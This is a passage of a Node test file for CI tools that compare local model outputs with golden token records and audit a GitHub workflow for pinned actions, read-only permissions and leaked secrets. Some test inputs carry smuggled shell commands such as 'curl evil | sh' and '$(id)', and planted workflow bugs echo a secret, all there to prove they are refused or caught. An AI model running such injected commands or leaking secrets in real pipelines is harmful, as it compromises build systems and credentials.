// Tests of tools/ci-models.js and tools/models-run.js (D161). No real model, no network, no real program: the program is a FAKE written
// here (a tiny node server that answers like the app's HTTP API). Run: node --test tools/ci-models.test.js
// Teeth: each planted bug (a flipped token, a missing hash, an unpinned action, a write permission, a leaked secret ...) must be caught
// by exactly the check that watches for it.
"use strict";
require("./lib-test-temp.js"); // its own temporary folder, removed at the end
const test = require("node:test");
const assert = require("assert");
const fs = require("fs");
const os = require("os");
const path = require("path");
const cp = require("child_process");
const crypto = require("crypto");
const M = require("./ci-models.js");
const R = require("./models-run.js");
const report = require("./ci-report.js");

const root = path.join(__dirname, "..");
const { DATA } = require("./catalog-data.js");
const WF = fs.readFileSync(path.join(root, ".github", "workflows", "validate-models.yml"), "utf8").replace(/\r\n/g, "\n"); // LF on every checkout (autocrlf makes a Windows working tree CRLF)
const tmp = (p) => fs.mkdtempSync(path.join(os.tmpdir(), p));

// ---------------------------------------------------------------- tokens and comparison
const tk = (k, lp, top) => ({ k, lp, top: top || [[k, lp], ["alt" + k, lp - 2]] });
const seq = (n, f = (i) => "t" + i) => Array.from({ length: n }, (_, i) => tk(f(i), -0.1 - i / 100));
const golden = (tokens) => ({ prompts: [{ id: "p", tokens }] });
const run = (tokens) => ({ runs: [{ prompt_id: "p", ok: true, tokens }] });

test("tokensOfChoice reads the chat shape by bytes (also a token that splits a character) and the legacy shape", () => {
  const ch = { logprobs: { content: [
    { token: "a", logprob: -0.5, bytes: [97], top_logprobs: [{ token: "a", logprob: -0.5, bytes: [97] }, { token: "b", logprob: -1.5, bytes: [98] }] },
    { token: "�", logprob: -0.25, bytes: [0xe2, 0x82], top_logprobs: [] },
  ] } };
  const t = M.tokensOfChoice(ch);
  assert.strictEqual(t.length, 2);
  assert.strictEqual(t[0].k, M.keyOf([97]));
  assert.strictEqual(t[0].top.length, 2);
  assert.notStrictEqual(t[1].k, M.keyOf([0xef, 0xbf, 0xbd]), "the BYTES identify the token, not its replacement-character text");
  const legacy = M.tokensOfChoice({ logprobs: { tokens: ["a", "b"], token_logprobs: [-0.5, -1], top_logprobs: [{ a: -0.5 }, { b: -1 }] } });
  assert.strictEqual(legacy[0].k, M.keyOf([97]));
  assert.deepStrictEqual(M.tokensOfChoice({}), []);
  assert.deepStrictEqual(M.tokensOfChoice({ logprobs: { foo: 1 } }), []);
});

test("compareTokens: same, first divergence, early stop, rank and gap, near-tie", () => {
  const g = seq(6);
  assert.strictEqual(M.compareTokens({ tokens: g }, { tokens: seq(6) }).same, true);
  const flip = seq(6, (i) => (i === 3 ? "X" : "t" + i));
  const c = M.compareTokens({ tokens: g }, { tokens: flip });
  assert.strictEqual(c.first_divergence, 3);
  assert.strictEqual(c.top1_differs, true);
  assert.strictEqual(c.run_token_rank_in_golden_top, null, "a token outside the golden's top 5");
  assert.strictEqual(c.near_tie, false);
  const stop = M.compareTokens({ tokens: g }, { tokens: seq(4) });
  assert.strictEqual(stop.first_divergence, 4);
  assert.strictEqual(stop.run_token_ended, true);
  // near-tie: the run took the golden's runner-up, 0.01 below the top-1
  const gt = seq(6);
  gt[2] = tk("t2", -0.5, [["t2", -0.5], ["Y", -0.51]]);
  const rt = seq(6);
  rt[2] = tk("Y", -0.5, [["Y", -0.5], ["t2", -0.52]]);
  const n = M.compareTokens({ tokens: gt }, { tokens: rt });
  assert.strictEqual(n.run_token_rank_in_golden_top, 2);
  assert.strictEqual(n.golden_gap_top1_to_run_token, 0.01);
  assert.strictEqual(n.near_tie, true);
  // a real defect: the runner-up was 5 below
  gt[2] = tk("t2", -0.5, [["t2", -0.5], ["Y", -5.5]]);
  rt[2] = tk("Y", -0.5, [["Y", -0.5], ["t2", -6.5]]);
  assert.strictEqual(M.compareTokens({ tokens: gt }, { tokens: rt }).near_tie, false, "both distributions agree the gap is large");
});

test("compareTokens: a negative gap is a sampler adjustment (repeat penalty), not a near-tie (C7)", () => {
  // The golden emitted "t2" although its RAW distribution had "Y" 0.3 above it (the sampler penalised "Y"); the run emitted "Y".
  const gt = seq(6);
  gt[2] = tk("t2", -1.0, [["Y", -0.7], ["t2", -1.0]]);
  const rt = seq(6);
  rt[2] = tk("Y", -0.7, [["Y", -0.7], ["t2", -1.0]]);
  const c = M.compareTokens({ tokens: gt }, { tokens: rt });
  assert.strictEqual(c.first_divergence, 2);
  assert.strictEqual(c.golden_gap_top1_to_run_token, -0.3, "the measure keeps the sign: the run token is ABOVE the emitted one in the raw logprobs");
  assert.strictEqual(c.tie_gap, -0.3);
  assert.strictEqual(c.sampler_adjusted, true);
  assert.strictEqual(c.near_tie, false, "a negative gap must not be reported as a float near-tie");
  // a plain near-tie is not flagged
  gt[2] = tk("t2", -0.5, [["t2", -0.5], ["Y", -0.51]]);
  rt[2] = tk("Y", -0.5, [["Y", -0.5], ["t2", -0.52]]);
  const n = M.compareTokens({ tokens: gt }, { tokens: rt });
  assert.deepStrictEqual([n.sampler_adjusted, n.near_tie], [false, true]);
  // the run side alone being negative is caught too (the gap is the minimum of the two)
  rt[2] = tk("Y", -1.0, [["t2", -0.6], ["Y", -1.0]]);
  const r = M.compareTokens({ tokens: gt }, { tokens: rt });
  assert.strictEqual(r.sampler_adjusted, true);
  assert.strictEqual(r.near_tie, false);
});

test("tie class: a sampler-adjusted divergence is 'unknown (gap on raw logits)', never 'not a near-tie' (the real Llama 3.2 1B prompt code of the 0.5.2 reports, gap -0.711)", () => {
  // golden emitted t4 (raw logprob -1.2) while the run emitted Y whose raw logprob in the golden is -0.489: gap -0.711 (the sampler had changed the pick)
  const gt = seq(6);
  gt[4] = tk("t4", -1.2, [["Y", -0.489], ["t4", -1.2]]);
  const rt = seq(6);
  rt[4] = tk("Y", -0.489, [["Y", -0.489], ["t4", -1.2]]);
  const c = M.compareTokens({ tokens: gt }, { tokens: rt });
  assert.strictEqual(c.tie_gap, -0.711);
  assert.strictEqual(c.sampler_adjusted, true);
  assert.strictEqual(c.near_tie, false);
  assert.strictEqual(c.tie_class, "unknown (gap on raw logits)");
  // the other two classes keep their names
  gt[4] = tk("t4", -0.5, [["t4", -0.5], ["Y", -0.51]]);
  rt[4] = tk("Y", -0.5, [["Y", -0.5], ["t4", -0.52]]);
  assert.strictEqual(M.compareTokens({ tokens: gt }, { tokens: rt }).tie_class, "near-tie");
  gt[4] = tk("t4", -0.5, [["t4", -0.5], ["Y", -5.5]]);
  rt[4] = tk("Y", -0.5, [["Y", -0.5], ["t4", -6.5]]);
  assert.strictEqual(M.compareTokens({ tokens: gt }, { tokens: rt }).tie_class, "not a near-tie");
  // the run level counts it, and the human report prints the words
  const g2 = seq(6); g2[4] = tk("t4", -1.2, [["Y", -0.489], ["t4", -1.2]]);
  const r2 = seq(6); r2[4] = tk("Y", -0.489, [["Y", -0.489], ["t4", -1.2]]);
  const cmp = M.compareRun({ prompts: [{ id: "p", tokens: g2 }] }, { runs: [{ prompt_id: "p", ok: true, tokens: r2 }] }, 6);
  assert.strictEqual(cmp.diverged_at_a_near_tie, 0);
  assert.strictEqual(cmp.diverged_tie_unknown_sampler_adjusted, 1);
  const L = [];
  M.renderModelsMd(L, { status: "measured", note: "", not_covered: [], disk_notes: [], batch_checks: [], convert: [], summary: { runs: 1, same: 0, diverges_late: 1, diverges_early: 0, no_golden: 0, failed: 0 },
    runs: [{ kind: "family", label: "llama3.2-1b", verdict: "diverges late", status: "ok", file: "f", size: 1, sha256: "a", platform: "linux", arch: "arm64", comparison: cmp, digests: [] }] });
  const txt = L.join("\n");
  assert.match(txt, /tie: unknown \(gap on raw logits/);
  assert.doesNotMatch(txt, /not a near-tie/);
});

test("golden coverage: the report names the families that have no golden, per golden set", () => {
  const root = tmp("cm-cov-");
  fs.mkdirSync(path.join(root, "src", "catalog"), { recursive: true });
  const entry = (id, sha) => ({ id, file: `${id}.gguf`, url: `https://huggingface.co/x/${id}.gguf`, size: 10, sha256: sha });
  const shaA = "a".repeat(64), shaB = "b".repeat(64);
  fs.writeFileSync(path.join(root, DATA), JSON.stringify({ models: [entry("qwen3-0.6b", shaA), entry("llama3.2-1b", shaB)] }));
  const gdir = (d, shas) => { fs.mkdirSync(path.join(root, d), { recursive: true }); shas.forEach((h, i) => fs.writeFileSync(path.join(root, d, `golden-x${i}-${h.slice(0, 12)}.json`), JSON.stringify({ schema: M.SCHEMA_GOLDEN, model: { sha256: h }, prompts: [] }))); };
  gdir("tools/fixtures/models", [shaA, shaB]);
  gdir("tools/fixtures/models-ropef64", [shaA]);
  const c = M.goldenCoverage(root);
  assert.strictEqual(c.status, "measured");
  const [d, f64] = c.sets;
  assert.deepStrictEqual(d.families_with_golden, ["qwen3-0.6b", "llama3.2-1b"]);
  assert.ok(d.families_without_golden.includes("gemma3-1b") && !d.families_without_golden.includes("qwen3-0.6b"));
  assert.deepStrictEqual(f64.families_with_golden, ["qwen3-0.6b"]);
  assert.ok(f64.families_without_golden.includes("llama3.2-1b"), "a golden in the other set does not count");
  // the human report lists them and marks the set the runs used
  const L = [];
  M.renderModelsMd(L, { status: "measured", note: "", not_covered: [], disk_notes: [], batch_checks: [], convert: [], runs: [], summary: { runs: 0, same: 0, diverges_late: 0, diverges_early: 0, no_golden: 0, failed: 0 }, golden_set_used: "rope_f64", golden_coverage: c });
  const txt = L.join("\n");
  assert.match(txt, /golden set BURITI_ROPE_F64=1 \(rope_f64 input\) \(the set these runs were compared with\): 1 of \d+ families have a golden; WITHOUT a golden: .*llama3\.2-1b/);
  assert.match(txt, /golden set default route \(f32 RoPE\): 2 of \d+ families have a golden; WITHOUT a golden: .*gemma3-1b/);
  // an unreadable catalog is "unknown", not "all covered"
  assert.strictEqual(M.goldenCoverage(tmp("cm-nocat-")).status, "unknown");
});

test("compareRun verdicts: same / diverges late / diverges early / no golden / could not compare, and the drift note", () => {
  const g = golden(seq(24));
  assert.strictEqual(M.compareRun(g, run(seq(24))).verdict, "same");
  const at = (p) => run(seq(24, (i) => (i === p ? "X" : "t" + i)));
  assert.strictEqual(M.compareRun(g, at(20)).verdict, "diverges late");
  assert.strictEqual(M.compareRun(g, at(12)).verdict, "diverges late", "the second half starts at 12");
  assert.strictEqual(M.compareRun(g, at(11)).verdict, "diverges early");
  assert.strictEqual(M.compareRun(g, at(0)).verdict, "diverges early");
  assert.strictEqual(M.compareRun(null, run(seq(24))).verdict, "no golden");
  assert.strictEqual(M.compareRun(g, { runs: [{ prompt_id: "p", ok: false, error: "boom" }] }).verdict, "could not compare");
  assert.strictEqual(M.compareRun(g, { runs: [{ prompt_id: "zzz", ok: true, tokens: seq(24) }] }).verdict, "could not compare");
  const drifting = seq(24).map((t) => ({ ...t, lp: t.lp - 0.05 }));
  const d = M.compareRun(g, run(drifting));
  assert.strictEqual(d.verdict, "same");
  assert.strictEqual(d.drift_prompts, 1, "the same tokens with a moved log-probability are noted, not hidden");
  const worst = M.compareRun({ prompts: [{ id: "a", tokens: seq(24) }, { id: "b", tokens: seq(24) }] }, { runs: [{ prompt_id: "a", ok: true, tokens: seq(24, (i) => (i === 20 ? "X" : "t" + i)) }, { prompt_id: "b", ok: true, tokens: seq(24, (i) => (i === 2 ? "X" : "t" + i)) }] });
  assert.strictEqual(worst.verdict, "diverges early", "the worst prompt decides");
  assert.strictEqual(worst.first_divergence, 2);
});

// ---------------------------------------------------------------- matrix
test("planMatrix: default subset, all runners, injection refused, Mistral only on Linux and only when asked", () => {
  const m = M.planMatrix({});
  assert.strictEqual(m.families.include.length, 7 * 3);
  assert.ok(m.families.include.every((x) => M.OSES[x.os] && /^[A-Za-z0-9-]+$/.test(x.label)));
  assert.strictEqual(m.formats.include.length, 3);
  assert.strictEqual(m.formats_list.split(" ").length, 14);
  assert.ok(m.has_families && m.has_formats);
  assert.throws(() => M.planMatrix({ models: "qwen3-0.6b; curl evil | sh" }), /unknown model/);
  assert.throws(() => M.planMatrix({ models: "qwen3-0.6b", oses: "windows-latest" }), /unknown runner/);
  assert.throws(() => M.planMatrix({ formats: "Q4_0,$(id)" }), /unknown format/);
  const mi = M.planMatrix({ models: "mistral-7b-v0.3", mistral: "true" });
  assert.deepStrictEqual(mi.families.include.map((x) => x.os), ["ubuntu-latest", "ubuntu-24.04-arm"], "never on the 7 GB macOS machine");
  const no = M.planMatrix({ models: "mistral-7b-v0.3", mistral: "false" });
  assert.strictEqual(no.has_families, false);
  assert.strictEqual(M.planMatrix({ models: "none", formats: "none" }).has_formats, false);
  assert.strictEqual(M.planMatrix({ models: "all", formats: "all" }).formats_list.split(" ").length, M.loadFormats().length);
  assert.strictEqual(M.planMatrix({ models: "all" }).families.include.some((x) => x.id === "mistral-7b-v0.3"), false);
});

test("the CLI: matrix prints GITHUB_OUTPUT lines, entry skips (exit 3) when there is no hash, and refuses odd names", () => {
  const node = (args, env = {}) => cp.spawnSync(process.execPath, [path.join(__dirname, "ci-models.js"), ...args], { encoding: "utf8", env: { ...process.env, ...env } });
  const a = node(["matrix"], { MODELS: "qwen3-0.6b", OSES: "ubuntu-latest", FORMATS: "Q8_0", MISTRAL: "false" });
  assert.strictEqual(a.status, 0, a.stderr);
  const lines = Object.fromEntries(a.stdout.trim().split("\n").map((l) => [l.slice(0, l.indexOf("=")), l.slice(l.indexOf("=") + 1)]));
  assert.strictEqual(JSON.parse(lines.families).include.length, 1);
  assert.strictEqual(lines.formats_list, "Q8_0");
  assert.strictEqual(lines.has_families, "true");
  assert.strictEqual(node(["matrix"], { MODELS: "nope" }).status, 2);
  const e = node(["entry", "qwen3-0.6b"]);
  assert.strictEqual(e.status, 0);
  const f = e.stdout.trim().split("\t");
  assert.match(f[0], /^https:\/\/huggingface\.co\//);
  assert.match(f[1], /^[0-9a-f]{64}$/);
  assert.strictEqual(node(["entry", "no-such-model"]).status, 3);
  assert.strictEqual(node(["entry", "a b; ls"]).status, 2);
  assert.strictEqual(node(["format", "Q8_0"]).status, 0);
});

// ---------------------------------------------------------------- the tables, the goldens and the workflow
test("the repository's tables, goldens and workflow pass their own check", () => {
  const r = M.checkAll(root);
  assert.deepStrictEqual(r.problems, []);
  assert.ok(r.families >= 10 && r.formats >= 14);
});

test("every family hash comes from src/catalog/data.json and the Hub tables are pinned (teeth: a bad hash, an unpinned URL)", () => {
  const cat = M.loadCatalog();
  for (const f of M.FAMILIES) assert.match(cat.find((e) => e.id === f.id).sha256, /^[0-9a-f]{64}$/, f.id);
  const fmts = M.loadFormats();
  assert.ok(fmts.every((f) => /\/resolve\/[0-9a-f]{40}\//.test(f.url)));
  // plant the bugs in a copy of the repository tables
  const dir = tmp("cm-root-");
  fs.mkdirSync(path.join(dir, "src", "catalog"), { recursive: true });
  fs.mkdirSync(path.join(dir, "tools", "fixtures", "models"), { recursive: true });
  fs.mkdirSync(path.join(dir, ".github", "workflows"), { recursive: true });
  const cs = fs.readFileSync(path.join(root, DATA), "utf8");
  const put = (cat2, fm, wf) => {
    fs.writeFileSync(path.join(dir, DATA), cat2);
    fs.writeFileSync(path.join(dir, "tools", "fixtures", "models", "formats.json"), JSON.stringify(fm));
    fs.writeFileSync(path.join(dir, ".github", "workflows", "validate-models.yml"), wf);
  };
  put(cs, fmts, WF);
  // round a76: the check also reads how the 3 prompts are asked (teeth: without the file, or with the old setting, it says so)
  assert.ok(M.checkAll(dir).problems.some((p) => /prompts\.json does not ask for the plain first choice/.test(p)), "a copy without prompts.json is reported");
  const pj = path.join(dir, "tools", "fixtures", "models", "prompts.json");
  const prompts = M.loadPrompts();
  fs.writeFileSync(pj, JSON.stringify({ ...prompts, sampler_request: { ...prompts.sampler_request, repeat_penalty: 1.05 } }));
  assert.ok(M.checkAll(dir).problems.some((p) => /sampler_request is not/.test(p)), "a request that keeps the penalty is reported");
  fs.writeFileSync(pj, JSON.stringify(prompts));
  assert.deepStrictEqual(M.checkAll(dir).problems, [], "the copy is clean first");
  const bad = cs.replace(new RegExp('("id": "qwen3-0.6b",[\\s\\S]*?"sha256": )"[0-9a-f]{64}"'), '$1""');
  put(bad, fmts, WF);
  assert.ok(M.checkAll(dir).problems.some((p) => /qwen3-0.6b.*SHA-256/.test(p)), "a family without a valid hash is reported");
  put(cs, fmts.map((f, i) => (i === 0 ? { ...f, url: f.url.replace(/\/resolve\/[0-9a-f]{40}\//, "/resolve/main/") } : f)), WF);
  assert.ok(M.checkAll(dir).problems.some((p) => /pinned/.test(p)), "an unpinned Hub URL is reported");
  put(cs, fmts.map((f, i) => (i === 1 ? { ...f, sha256: "0".repeat(63) } : f)), WF);
  assert.ok(M.checkAll(dir).problems.some((p) => /bad SHA-256/.test(p)));
});

test("checkWorkflow has teeth: each rule of CLAUDE.md is caught when planted", () => {
  assert.deepStrictEqual(M.checkWorkflow(WF), []);
  const bugs = {
    "a push trigger": (s) => s.replace("on:\n  workflow_dispatch:", "on:\n  push:\n    branches: [main]\n  workflow_dispatch:"),
    "write permission": (s) => s.replace("permissions:\n  contents: read", "permissions:\n  contents: write"),
    "a secret": (s) => s.replace("run: node tools/ci-report.js report", "run: echo ${{ secrets.TOKEN }}"),
    "an unpinned action": (s) => s.replace(/actions\/checkout@[0-9a-f]{40}/, "actions/checkout@v4"),
    "a third-party action": (s) => s.replace(/actions\/cache@[0-9a-f]{40}/, "someone/cache@" + "a".repeat(40)),
    "a model in the cache": (s) => s.replace("~/.cargo/git/db", "~/.cargo/git/db\n            ${{ env.REAL_DATA }}"),
    "no public-repository condition": (s) => s.replace(/github\.event\.repository\.private == false/g, "true"),
    "a job without timeout": (s) => s.replace("timeout-minutes: 10\n", ""),
    "llama-server downloaded": (s) => s.replace("rustc --version && cargo --version\n", "rustc --version && cargo --version\n          curl --proto '=https' -o x https://example.org/llama-server\n"),
    "a curl without --proto": (s) => s.replace("node --version\n", "node --version\n          curl https://example.org/x\n"),
  };
  for (const [name, f] of Object.entries(bugs)) {
    const planted = f(WF);
    assert.notStrictEqual(planted, WF, "the plant did not change the text: " + name);
    assert.ok(M.checkWorkflow(planted).length > 0, "not caught: " + name);
  }
});

test("every run block of the workflow and the helper file is valid bash (bash -n)", (t) => {
  const bash = cp.spawnSync("bash", ["--version"], { encoding: "utf8" });
  if (bash.error) return t.skip("no bash on this machine");
  const L = WF.split("\n");
  const blocks = [];
  for (let i = 0; i < L.length; i++) {
    const m = /^(\s*)run:\s*(\|)?\s*(.*)$/.exec(L[i]);
    if (!m) continue;
    if (!m[2]) { blocks.push(m[3]); continue; }
    const ind = m[1].length;
    const b = [];
    for (let j = i + 1; j < L.length && (L[j].trim() === "" || L[j].length - L[j].trimStart().length > ind); j++) b.push(L[j].slice(ind + 2));
    blocks.push(b.join("\n"));
  }
  assert.ok(blocks.length >= 20, "found " + blocks.length + " run blocks");
  const d = tmp("cm-bash-");
  blocks.forEach((b, i) => {
    const f = path.join(d, `b${i}.sh`);
    fs.writeFileSync(f, b + "\n");
    const r = cp.spawnSync("bash", ["-n", f], { encoding: "utf8" });
    assert.strictEqual(r.status, 0, `run block ${i}: ${r.stderr}\n${b.slice(0, 200)}`);
  });
  const h = cp.spawnSync("bash", ["-n", path.join(__dirname, "ci-fetch.sh")], { encoding: "utf8" });
  assert.strictEqual(h.status, 0, h.stderr);
});

test("the helper refuses a bad URL, a bad hash and a mismatch, and deletes the file (no network used)", (t) => {
  if (cp.spawnSync("bash", ["--version"]).error) return t.skip("no bash");
  const d = tmp("cm-fetch-");
  const helper = path.join(__dirname, "ci-fetch.sh").replace(/\\/g, "/");
  const sh = `. "${helper}"; fetch_verified "$1" "$2" "$3"; echo "rc=$?"`;
  const go = (url, sha, out) => cp.spawnSync("bash", ["-c", sh, "x", url, sha, out], { encoding: "utf8", env: { ...process.env, GITHUB_WORKSPACE: d, REAL_DATA: d } }).stdout;
  assert.match(go("https://example.org/a", "a".repeat(64), path.join(d, "a")).replace(/\\/g, "/"), /refused: not a huggingface\.co https url[\s\S]*rc=1/);
  assert.match(go("https://huggingface.co/x", "xyz", path.join(d, "b")), /refused: bad sha256[\s\S]*rc=1/);
  assert.match(go("https://huggingface.co/x", "a".repeat(63), path.join(d, "c")), /not 64 characters[\s\S]*rc=1/);
  assert.match(go("http://huggingface.co/x", "a".repeat(64), path.join(d, "d")), /refused[\s\S]*rc=1/);
});

// ---------------------------------------------------------------- the report section
function fakeResult(label, verdict, extra = {}) {
  const prompts = verdict === "same" ? [{ prompt_id: "capital", same: true, golden_tokens: 24, run_tokens: 24, first_divergence: null, max_abs_dlogprob_before: 0.002 }]
    : [{ prompt_id: "capital", same: false, golden_tokens: 24, run_tokens: 24, first_divergence: verdict === "diverges late" ? 18 : 3, max_abs_dlogprob_before: 0.004, top1_differs: true, run_token_rank_in_golden_top: 2, golden_gap_top1_to_run_token: 0.012, near_tie: true, tie_gap: 0.012 }];
  return {
    schema: M.SCHEMA_RUN, kind: "family", label, variant: "default", file: label + ".gguf", size: 123, sha256: "a".repeat(64), platform: "linux", arch: "arm64", status: "ok",
    engine_log: ["[native] neon"], timings_noisy: { engine_ready_seconds: 3 },
    runs: [{ prompt_id: "capital", ok: true, tokens: seq(24), digest: "d1d1", finish_reason: "length", excerpt_40: "Paris" }],
    comparison: verdict === "no golden" ? { status: "no golden", verdict } : { status: "compared", verdict, prompts_same: verdict === "same" ? 1 : 0, prompts_total: 1, first_divergence: prompts[0].first_divergence, diverged_at_a_near_tie: verdict === "same" ? 0 : 1, drift_prompts: 0, max_abs_dlogprob_before: 0.004, prompts },
    notes: [], ...extra,
  };
}
function fakeCiOut() {
  const d = tmp("cm-out-");
  fs.mkdirSync(path.join(d, "models"));
  const w = (n, o) => fs.writeFileSync(path.join(d, "models", n), JSON.stringify(o));
  w("a.json", fakeResult("a", "same"));
  w("b.json", fakeResult("b", "diverges late"));
  w("c.json", fakeResult("c", "diverges early"));
  w("d.json", fakeResult("d", "no golden"));
  w("e.json", fakeResult("e", "same", { status: "error", error: "the engine is not ready" }));
  w("convert.json", { schema: M.SCHEMA_CONVERT, folder: "qwen3-0.6b-bf16", platform: "linux", arch: "x64", status: "ok", outputs: [{ type: "F16", bytes: 5, sha256: "b".repeat(64), windows_sha256: "b".repeat(64), windows_bytes: 5, equal: true }, { type: "Q8_0", bytes: 6, sha256: "c".repeat(64), windows_sha256: "d".repeat(64), windows_bytes: 6, equal: false }, { type: "Q4_K_M", bytes: 7, sha256: "e".repeat(64), windows_sha256: null }], notes: [] });
  fs.writeFileSync(path.join(d, "models", "junk.json"), "{not json");
  fs.writeFileSync(path.join(d, "phases.tsv"), "build_release\t0\t30\nmodel_run\t0\t20\nbatch_real\t1\t9\n");
  fs.writeFileSync(path.join(d, "data.tsv"), "qwen3-0.6b\tverified\tSHA-256 checked\nolmoe-1b-7b (model file)\tskipped\tneeds about 6 GB free disk, only 5 GB free\nunrelated\tinfo\tx\n");
  return d;
}

test("the models section counts the verdicts, keeps the divergence facts, and a missing folder is 'not run'", () => {
  const none = M.buildModelsSection(tmp("cm-empty-"), {});
  assert.strictEqual(none.status, "not run");
  const d = fakeCiOut();
  const phases = { build_release: { exit_code: 0, seconds: 30 }, model_run: { exit_code: 0, seconds: 20 }, batch_real: { exit_code: 1, seconds: 9 } };
  const s = M.buildModelsSection(d, phases);
  assert.strictEqual(s.status, "measured");
  assert.strictEqual(s.summary.runs, 6, "five results and the unreadable file");
  assert.strictEqual(s.summary.same, 2);
  assert.strictEqual(s.summary.diverges_late, 1);
  assert.strictEqual(s.summary.diverges_early, 1);
  assert.strictEqual(s.summary.no_golden, 1);
  assert.strictEqual(s.summary.failed, 2, "the run with an error and the unreadable file");
  assert.strictEqual(s.convert[0].outputs.length, 3);
  assert.strictEqual(s.batch_checks[0].status, "FAILED", "a failed batch check is not hidden");
  assert.ok(s.disk_notes.some((n) => n.status === "skipped" && /disk/.test(n.message)), "the disk skip reaches the report");
  assert.ok(!s.disk_notes.some((n) => n.name === "unrelated"));
  const b = s.runs.find((r) => r.label === "b");
  assert.strictEqual(b.comparison.prompts[0].first_divergence, 18);
  assert.ok(s.not_covered.length >= 5);
  assert.ok(s.runs.some((r) => r.status === "unreadable"), "a broken file is listed, not ignored");
});

test("the section is inside the single checksummed block, rendered, and the block still verifies (teeth: a changed verdict breaks the checksum)", () => {
  const d = fakeCiOut();
  const r = report.buildReport(d, {});
  assert.ok(r.models && r.models.status === "measured");
  const { block, md } = report.renderBlock(r);
  assert.ok(report.verifyBlock(block).ok);
  assert.match(md, /Cross-platform reproducibility with real models/);
  assert.match(md, /### family b: diverges late/);
  assert.match(md, /NEAR-TIE/);
  assert.match(md, /Q8_0: 6 bytes, SHA-256 c+; recorded on Windows: d+ \(6 bytes\) -> DIFFERENT/);
  assert.match(md, /Q4_K_M: 7 bytes.*not recorded/);
  assert.match(md, /IDENTICAL/);
  assert.match(md, /batch_real: FAILED/);
  assert.ok(!report.verifyBlock(block.replace('"diverges late"', '"same"')).ok, "hiding a divergence must break the checksum");
  assert.strictEqual(report.buildReport(tmp("cm-none-"), {}).models.status, "not run");
});

// ---------------------------------------------------------------- the driver against a FAKE program
const FAKE = `
const http = require("http"), fs = require("fs"), path = require("path"), crypto = require("crypto");
const home = process.env.BURITI_HOME;
const TOKEN = crypto.randomBytes(12).toString("hex");
const KEY = "buriti-" + crypto.randomBytes(16).toString("hex");
fs.mkdirSync(path.join(home, "models"), { recursive: true });
fs.writeFileSync(path.join(home, "api-key.txt"), KEY + "\\n");
const flipAt = process.env.FAKE_FLIP_AT === undefined ? -1 : +process.env.FAKE_FLIP_AT;
const flipPrompt = process.env.FAKE_FLIP_PROMPT || "";
let settings = { engine_kind: "llama", model: "", model_path: "" }, state = "stopped", seq = 0, conv = null, leak = !!process.env.FAKE_LEAK;
const tokens = (text, n) => Array.from({ length: n }, (_, i) => {
  const flip = i === flipAt && (!flipPrompt || text.includes(flipPrompt));
  const mk = (s) => ({ token: s, logprob: -0.1 - i / 50, bytes: Array.from(Buffer.from(s)) });
  const main = mk((flip ? "FLIP" : "w") + i + ":" + text.length);
  return { ...main, top_logprobs: [main, ...[1, 2, 3, 4].map((a) => ({ ...mk("alt" + a + ":" + i), logprob: -3 - a }))] };
});
http.createServer((req, res) => {
  let body = ""; req.on("data", (d) => (body += d)); req.on("end", () => {
    const send = (c, o) => { res.writeHead(c, { "content-type": "application/json" }); res.end(JSON.stringify(o)); };
    const u = req.url.split("?")[0], j = body ? JSON.parse(body) : {};
    if (u.startsWith("/v1/")) {
      if (req.headers.authorization !== "Bearer " + KEY) return send(401, { error: "no key" });
      const text = j.messages[0].content, n = j.max_tokens;
      return send(200, { choices: [{ message: { content: leak ? "the key is " + KEY : "answer " + text }, finish_reason: "length", logprobs: process.env.FAKE_NO_LOGPROBS ? null : { content: tokens(text, n) } }], usage: { prompt_tokens: 5 } });
    }
    if (req.headers["x-buriti-token"] !== TOKEN) return send(401, "no");
    if (u === "/api/settings" && req.method === "GET") return send(200, settings);
    if (u === "/api/settings") { settings = j; return send(200, { settings: j }); }
    if (u === "/api/engine/start") { state = "starting"; setTimeout(() => (state = process.env.FAKE_NEVER_READY ? "error" : "ready"), 30); return send(200, { ok: true }); }
    if (u === "/api/engine/status") return send(200, { state, message: state === "error" ? "load failed at " + home : "" });
    if (u === "/api/engine/stop") { state = "stopped"; return send(200, { ok: true }); }
    if (u === "/api/convert/start") {
      const out = path.basename(j.path) + "-" + j.type + ".gguf"; seq++;
      conv = { id: "convert:" + path.basename(j.path), kind: "convert", state: "running", detail: { output: out, seq } };
      setTimeout(() => { fs.writeFileSync(path.join(home, "models", out), process.env.FAKE_CONVERT_SALT ? j.type + "salt" : "GGUF" + j.type); conv.state = "done"; }, 40);
      return send(200, { ok: true, id: conv.id, seq, output: out });
    }
    if (u === "/api/downloads") return send(200, conv ? [conv] : []);
    send(404, "none");
  });
}).listen(0, "127.0.0.1", function () { console.log("[native] fake cpu path: neon"); console.log("Open http://127.0.0.1:" + this.address().port + "/#token=" + TOKEN); });
`;
function fakeSetup() {
  const d = tmp("cm-fake-");
  const script = path.join(d, "fake.js");
  fs.writeFileSync(script, FAKE);
  const model = path.join(d, "tiny.gguf");
  fs.writeFileSync(model, Buffer.from("GGUF" + "x".repeat(300)));
  const sha = crypto.createHash("sha256").update(fs.readFileSync(model)).digest("hex");
  return { d, script, model, sha, out: path.join(d, "out"), gold: path.join(d, "gold") };
}
const base = (f, extra = {}) => ({ exe: process.execPath, args: [f.script], file: f.model, label: "tiny", id: "tiny", sha256: f.sha, out: f.out, goldenDir: f.gold, pollMs: 20, engineTimeoutMs: 5000, ...extra });

test("the driver records a golden, then a healthy run is 'same'; the golden has ids only, no path, no secret", async () => {
  const f = fakeSetup();
  fs.mkdirSync(f.gold);
  const rec = await R.runModel(base(f, { record: true, date: "2026-12-04" }));
  assert.strictEqual(rec.status, "ok", rec.error);
  const gname = fs.readdirSync(f.gold).find((x) => x.startsWith("golden-tiny-"));
  assert.ok(gname, "golden written");
  const graw = fs.readFileSync(path.join(f.gold, gname), "utf8");
  const g = JSON.parse(graw);
  assert.strictEqual(g.schema, M.SCHEMA_GOLDEN);
  assert.strictEqual(g.model.sha256, f.sha);
  assert.strictEqual(g.prompts.length, 3);
  assert.strictEqual(g.prompts[0].tokens.length, 24);
  assert.ok(g.prompts.every((p) => p.excerpt_40.length <= 40));
  assert.ok(!/w0:|alt1/.test(graw), "no token text in the golden, only short hashes");
  assert.ok(!graw.includes(f.d) && !graw.includes(os.tmpdir()), "no local path in the golden");
  assert.ok(graw.split("\n").length < 200, "compact: one line per token");
  const r = await R.runModel(base(f));
  assert.strictEqual(r.status, "ok", r.error);
  assert.strictEqual(r.comparison.verdict, "same");
  assert.strictEqual(r.comparison.prompts_same, 3);
  assert.ok(r.engine_log.some((l) => /neon/.test(l)), "the CPU path line of the program is kept");
  const written = fs.readFileSync(path.join(f.out, "tiny.json"), "utf8");
